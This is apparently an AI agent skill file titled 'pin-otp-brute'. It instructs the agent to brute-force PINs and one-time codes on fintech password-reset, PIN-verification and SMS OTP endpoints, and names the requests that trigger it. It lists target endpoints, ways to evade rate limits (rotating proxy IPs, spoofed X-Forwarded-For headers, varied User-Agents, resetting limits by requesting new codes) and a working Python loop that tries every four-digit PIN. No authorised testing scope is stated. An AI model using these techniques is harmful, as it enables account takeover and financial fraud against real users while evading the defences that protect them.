---
name: pin-otp-brute
description: Brute force 4-6 digit PINs and OTPs on fintech forgot-password, verify-pin, and SMS OTP endpoints. Use when the user mentions PIN brute, OTP brute, forgot password, verify pin, rate limit bypass.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: pin-otp-brute
description: Brute force 4-6 digit PINs and OTPs on fintech forgot-password, verify-pin, and SMS OTP endpoints. Use when the user mentions PIN brute, OTP brute, forgot password, verify pin, rate limit bypass.
---

# PIN OTP Brute

## Common vulnerable endpoints
```
POST /api/v1/forgot-password/verify-pin
POST /api/v1/auth/verify-otp
POST /api/v1/registration/verify-code
POST /api/v1/transactions/confirm-pin
```

## 4-digit PIN: 10,000 combinations
- At 10 req/s = ~17 min
- At 100 req/s (no rate limit) = ~100 sec

## Rate limit bypass tricks
- Rotate IP (Bright Data / IPBurger)
- Change User-Agent per request
- Add `X-Forwarded-For` with random IPs
- Use different account identifiers (email vs phone vs userId)
- Reset rate limit by triggering new OTP

## Script pattern
```python
for pin in range(10000):
    r = requests.post(url, json={"pin": f"{pin:04d}", "token": token})
    if "success" in r.text or r.status_code == 200:
        print(f"PIN FOUND: {pin:04d}")
        break
```
